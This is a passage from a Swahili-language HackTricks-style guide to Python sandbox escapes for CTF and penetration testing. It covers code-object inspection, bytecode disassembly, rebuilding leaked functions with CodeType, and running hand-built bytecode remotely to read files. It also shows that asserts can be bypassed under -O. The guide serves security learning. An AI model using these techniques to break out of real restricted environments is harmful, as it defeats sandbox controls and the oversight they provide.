['__class__', '__cmp__', '__delattr__', '__doc__', '__eq__', '__format__', '__ge__', '__getattribute__', '__gt__', '__hash__', '__init__', '__le__', '__lt__', '__ne__', '__new__', '__reduce__', '__reduce_ex__', '__repr__', '__setattr__', '__sizeof__', '__str__', '__subclasshook__', 'co_argcount', 'co_cellvars', 'co_code', 'co_consts', 'co_filename', 'co_firstlineno', 'co_flags', 'co_freevars', 'co_lnotab', 'co_name', 'co_names', 'co_nlocals', 'co_stacksize', 'co_varnames']
```

### <span class="translation-source-anchor" id="getting-code-information"></span>Kupata Taarifa za Msimbo

```python
# Another example
s = '''
a = 5
b = 'text'
def f(x):
    return x
f(5)
'''
c=compile(s, "", "exec")

# __doc__: Get the description of the function, if any
print.__doc__

# co_consts: Constants
get_flag.__code__.co_consts
(None, 1, 'secretcode', 'some', 'array', 'THIS-IS-THE-FALG!', 'Nope')

c.co_consts #Remember that the exec mode in compile() generates a bytecode that finally returns None.
(5, 'text', <code object f at 0x7f9ca0133540, file "", line 4>, 'f', None

# co_names: Names used by the bytecode which can be global variables, functions, and classes or also attributes loaded from objects.
get_flag.__code__.co_names
()

c.co_names
('a', 'b', 'f')


#co_varnames: Local names used by the bytecode (arguments first, then the local variables)
get_flag.__code__.co_varnames
('some_input', 'var1', 'var2', 'var3')

#co_cellvars: Nonlocal variables These are the local variables of a function accessed by its inner functions.
get_flag.__code__.co_cellvars
()

#co_freevars: Free variables are the local variables of an outer function which are accessed by its inner function.
get_flag.__code__.co_freevars
()

#Get bytecode
get_flag.__code__.co_code
'd\x01\x00}\x01\x00d\x02\x00}\x02\x00d\x03\x00d\x04\x00g\x02\x00}\x03\x00|\x00\x00|\x02\x00k\x02\x00r(\x00d\x05\x00Sd\x06\x00Sd\x00\x00S'
```

### <span class="translation-source-anchor" id="disassembly-a-function"></span>**Kutenganisha msimbo wa kitendakazi**

```python
import dis
dis.dis(get_flag)
  2           0 LOAD_CONST               1 (1)
              3 STORE_FAST               1 (var1)

  3           6 LOAD_CONST               2 ('secretcode')
              9 STORE_FAST               2 (var2)

  4          12 LOAD_CONST               3 ('some')
             15 LOAD_CONST               4 ('array')
             18 BUILD_LIST               2
             21 STORE_FAST               3 (var3)

  5          24 LOAD_FAST                0 (some_input)
             27 LOAD_FAST                2 (var2)
             30 COMPARE_OP               2 (==)
             33 POP_JUMP_IF_FALSE       40

  6          36 LOAD_CONST               5 ('THIS-IS-THE-FLAG!')
             39 RETURN_VALUE

  8     >>   40 LOAD_CONST               6 ('Nope')
             43 RETURN_VALUE
             44 LOAD_CONST               0 (None)
             47 RETURN_VALUE
```

Kumbuka kwamba **ikiwa huwezi kuingiza `dis` kwenye sandbox ya Python** , unaweza kupata **bytecode** ya kitendakazi (`get_flag.func_code.co_code`) na **kuutenganisha** kwenye kompyuta yako. Hutaona maudhui ya vigeu vinavyopakiwa (`LOAD_CONST`), lakini unaweza kuyakisia kutoka kwa (`get_flag.func_code.co_consts`) kwa sababu `LOAD_CONST`pia huonyesha nafasi ya kigeu kinachopakiwa.

```python
dis.dis('d\x01\x00}\x01\x00d\x02\x00}\x02\x00d\x03\x00d\x04\x00g\x02\x00}\x03\x00|\x00\x00|\x02\x00k\x02\x00r(\x00d\x05\x00Sd\x06\x00Sd\x00\x00S')
          0 LOAD_CONST          1 (1)
          3 STORE_FAST          1 (1)
          6 LOAD_CONST          2 (2)
          9 STORE_FAST          2 (2)
         12 LOAD_CONST          3 (3)
         15 LOAD_CONST          4 (4)
         18 BUILD_LIST          2
         21 STORE_FAST          3 (3)
         24 LOAD_FAST           0 (0)
         27 LOAD_FAST           2 (2)
         30 COMPARE_OP          2 (==)
         33 POP_JUMP_IF_FALSE    40
         36 LOAD_CONST          5 (5)
         39 RETURN_VALUE
    >>   40 LOAD_CONST          6 (6)
         43 RETURN_VALUE
         44 LOAD_CONST          0 (0)
         47 RETURN_VALUE
```

## <span class="translation-source-anchor" id="compiling-python"></span>Kukusanya Python

Sasa, hebu tuseme kwamba kwa namna fulani unaweza **kutupa taarifa kuhusu kitendakazi ambacho huwezi kutekeleza** , lakini **unahitaji** **kukitekeleza** .\
Kama ilivyo kwenye mfano ufuatao, **unaweza kufikia kipengee cha msimbo** cha kitendakazi hicho, lakini kwa kusoma tu msimbo uliotenganishwa **hujui jinsi ya kukokotoa bendera** (_wazia kitendakazi changamani zaidi cha `calc_flag`_).<sup>[[3]](#references)</sup>

```python
def get_flag(some_input):
    var1=1
    var2="secretcode"
    var3=["some","array"]
    def calc_flag(flag_rot2):
        return ''.join(chr(ord(c)-2) for c in flag_rot2)
    if some_input == var2:
        return calc_flag("VjkuKuVjgHnci")
    else:
        return "Nope"
```

### <span class="translation-source-anchor" id="creating-the-code-object"></span>Kuunda kipengee cha msimbo

Kwanza kabisa, tunahitaji kujua **jinsi ya kuunda na kutekeleza kipengee cha msimbo** ili tuweze kuunda kimoja cha kutekeleza kitendakazi chetu kilichovujishwa:

```python
code_type = type((lambda: None).__code__)
# Check the following hint if you get an error in calling this
code_obj = code_type(co_argcount, co_kwonlyargcount,
               co_nlocals, co_stacksize, co_flags,
               co_code, co_consts, co_names,
               co_varnames, co_filename, co_name,
               co_firstlineno, co_lnotab, freevars=None,
               cellvars=None)

# Execution
eval(code_obj) #Execute as a whole script

# If you have the code of a function, execute it
mydict = {}
mydict['__builtins__'] = __builtins__
function_type(code_obj, mydict, None, None, None)("secretcode")
```

> [!TIP]
> Kulingana na toleo la Python, **vigezo** vya `code_type` vinaweza kuwa na **mpangilio tofauti**. Njia bora ya kujua mpangilio wa vigezo katika toleo la Python unalotumia ni kuendesha:
>
> ```
> import types
> types.CodeType.__doc__
> 'code(argcount, posonlyargcount, kwonlyargcount, nlocals, stacksize,\n      flags, codestring, constants, names, varnames, filename, name,\n      firstlineno, lnotab[, freevars[, cellvars]])\n\nCreate a code object.  Not for the faint of heart.'
> ```

### <span class="translation-source-anchor" id="recreating-a-leaked-function"></span>Kuunda upya kitendakazi kilichovujishwa

> [!WARNING]
> Katika mfano ufuatao, tutachukua moja kwa moja kutoka kwenye kipengee cha msimbo wa kitendakazi data yote inayohitajika ili kukiunda upya. Katika **mfano halisi**, **utahitaji kuvuja** **thamani** zote za kutekeleza chaguo la kukokotoa **`code_type`** .

```python
fc = get_flag.__code__
# In a real situation the values like fc.co_argcount are the ones you need to leak
code_obj = code_type(fc.co_argcount, fc.co_kwonlyargcount, fc.co_nlocals, fc.co_stacksize, fc.co_flags, fc.co_code, fc.co_consts, fc.co_names, fc.co_varnames, fc.co_filename, fc.co_name, fc.co_firstlineno, fc.co_lnotab, cellvars=fc.co_cellvars, freevars=fc.co_freevars)

mydict = {}
mydict['__builtins__'] = __builtins__
function_type(code_obj, mydict, None, None, None)("secretcode")
#ThisIsTheFlag
```

### <span class="translation-source-anchor" id="bypass-defenses"></span>Kukwepa Ulinzi

Katika mifano iliyotangulia mwanzoni mwa chapisho hili, unaweza kuona **jinsi ya kutekeleza msimbo wowote wa Python kwa kutumia chaguo la kukokotoa `compile`**. Hili linavutia kwa sababu unaweza **kutekeleza hati nzima** zenye vitanzi na kila kitu ndani ya **mstari mmoja** (na tunaweza kufanya vivyo hivyo kwa kutumia **`exec`**).\
Hata hivyo, wakati mwingine inaweza kuwa muhimu **kuunda** **kitu kilichokompailiwa** kwenye mashine ya ndani na kukitekeleza kwenye **mashine ya CTF** (kwa mfano, kwa sababu hatuna chaguo la kukokotoa `compiled` kwenye CTF).

Kwa mfano, tukompaili na kutekeleza wenyewe chaguo la kukokotoa linalosoma _./poc.py_:

```python
#Locally
def read():
    return open("./poc.py",'r').read()

read.__code__.co_code
't\x00\x00d\x01\x00d\x02\x00\x83\x02\x00j\x01\x00\x83\x00\x00S'
```

```python
#On Remote
function_type = type(lambda: None)
code_type = type((lambda: None).__code__) #Get <type 'type'>
consts = (None, "./poc.py", 'r')
bytecode = 't\x00\x00d\x01\x00d\x02\x00\x83\x02\x00j\x01\x00\x83\x00\x00S'
names = ('open','read')

# And execute it using eval/exec
eval(code_type(0, 0, 3, 64, bytecode, consts, names, (), 'noname', '<module>', 1, '', (), ()))

#You could also execute it directly
mydict = {}
mydict['__builtins__'] = __builtins__
codeobj = code_type(0, 0, 3, 64, bytecode, consts, names, (), 'noname', '<module>', 1, '', (), ())
function_type(codeobj, mydict, None, None, None)()
```

Ikiwa huwezi kufikia `eval` au `exec`, unaweza kuunda **chaguo la kukokotoa linalofaa**, lakini kuliita moja kwa moja kwa kawaida kutashindwa kwa ujumbe huu: _constructor haipatikani katika hali yenye vizuizi_. Kwa hiyo unahitaji **chaguo la kukokotoa ambalo halipo katika mazingira yenye vizuizi ili liite chaguo hili la kukokotoa.**

```python
#Compile a regular print
ftype = type(lambda: None)
ctype = type((lambda: None).func_code)
f = ftype(ctype(1, 1, 1, 67, '|\x00\x00GHd\x00\x00S', (None,), (), ('s',), 'stdin', 'f', 1, ''), {})
f(42)
```

## <span class="translation-source-anchor" id="decompiling-compiled-python"></span>Kutengua Kompilesheni ya Python Iliyokompailiwa

Kwa kutumia zana kama [**https://www.decompiler.com/**](https://www.decompiler.com), mtu anaweza **kutengua kompilesheni** ya msimbo wa Python uliokompailiwa.

**Tazama mafunzo haya**:


{{#ref}}
../../basic-forensic-methodology/specific-software-file-type-tricks/.pyc.md
{{#endref}}

## <span class="translation-source-anchor" id="misc-python"></span>Mambo Mengine ya Python

### <span class="translation-source-anchor" id="assert"></span>Thibitisha

Python inapotekelezwa ikiwa na uboreshaji kwa kutumia kigezo `-O`, kauli za assert na msimbo wowote unaotegemea thamani ya **debug** huondolewa.\
Kwa hiyo, ukaguzi kama ufuatao:<sup>[[6]](#references)</sup>

```python
def check_permission(super_user):
    try:
        assert(super_user)
        print("\nYou are a super user\n")
    except AssertionError:
        print(f"\nNot a Super User!!!\n")
```

utakwepwa

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Pyjail](https://lbarman.ch/blog/pyjail/)
- [2] [Kukwepa Sandbox ya Python - CTF Wiki](https://ctf-wiki.github.io/ctf-wiki/pwn/linux/sandbox/python-sandbox-escape/)
- [3] [Kukwepa sandbox ya Python (maelezo ya mashindano ya kufuzu ya NdH 2013)](https://blog.delroth.net/2013/03/escaping-a-python-sandbox-ndh-2013-quals-writeup/)
- [4] [Kukwepa 'sandbox' ya Python](https://gynvael.coldwind.pl/n/python_sandbox_escape)
- [5] [Eval kwa kweli ni hatari](https://nedbatchelder.com/blog/201206/eval_really_is_dangerous.html)
- [6] [Jinsi Assertions Zinavyoweza Kufanya Udukiwe](https://infosecwriteups.com/how-assertions-can-get-you-hacked-da22c84fb8f6)
- [7] [CVE-2023-33733 (Tathmini ya usemi wa ReportLab rl_safe_eval na RCE) – NVD](https://nvd.nist.gov/vuln/detail/cve-2023-33733)
- [8] [c53elyas/CVE-2023-33733 PoC na maelezo ya kiufundi](https://github.com/c53elyas/CVE-2023-33733)
- [9] [0xdf: University (HTB) – Kutumia udhaifu wa xhtml2pdf/ReportLab CVE-2023-33733 kupata RCE](https://0xdf.gitlab.io/2025/08/09/htb-university.html)
- [10] [0xdf: HTB Interpreter – RCE ya Mirth Connect XStream, kuvunja hash za Mirth, na kupandisha marupurupu kupitia tathmini ya f-string ya Flask](https://0xdf.gitlab.io/2026/05/30/htb-interpreter.html)
- [11] [SECCON CTF 2022 Quals: Maandishi ya waandishi (Kiingereza)](https://blog.arkark.dev/2022/11/18/seccon-en/#misc-latexipy)
- [12] [Anatomia ya RCE katika LLM - Blogu ya Utafiti wa Vitisho ya CyberArk](https://www.cyberark.com/resources/threat-research-blog/anatomy-of-an-llm-rce)
- [13] [Maandishi ya waandishi wa BuckeyeCTF 2024](https://corgi.rip/posts/buckeye-writeups/)
- [14] [GeeksforGeeks – Athari ya kiusalama katika str.format() ya Python](https://www.geeksforgeeks.org/vulnerability-in-str-format-in-python/)
- [15] [ur4ndom – GCTF 2022 Kisanduku cha Mti](https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/)
- [16] [checkoway.net - Tafakari - Pickle](https://checkoway.net/musings/pickle)
- [17] [Kuvunja Sandbox ya Python ya AWS MCP](https://xplo1t-sec.github.io/posts/breaking-the-aws-mcp-python-sandbox/)
- [18] [PEP 634 - Ulinganishaji wa Miundo ya Kimuundo: Uainisho](https://peps.python.org/pep-0634/#class-patterns)
- [19] [Hati za Python - Vitendaji Vilivyojengewa Ndani: `eval()` na `str()`](https://docs.python.org/3/library/functions.html)

{{#include ../../../banners/hacktricks-training.md}}
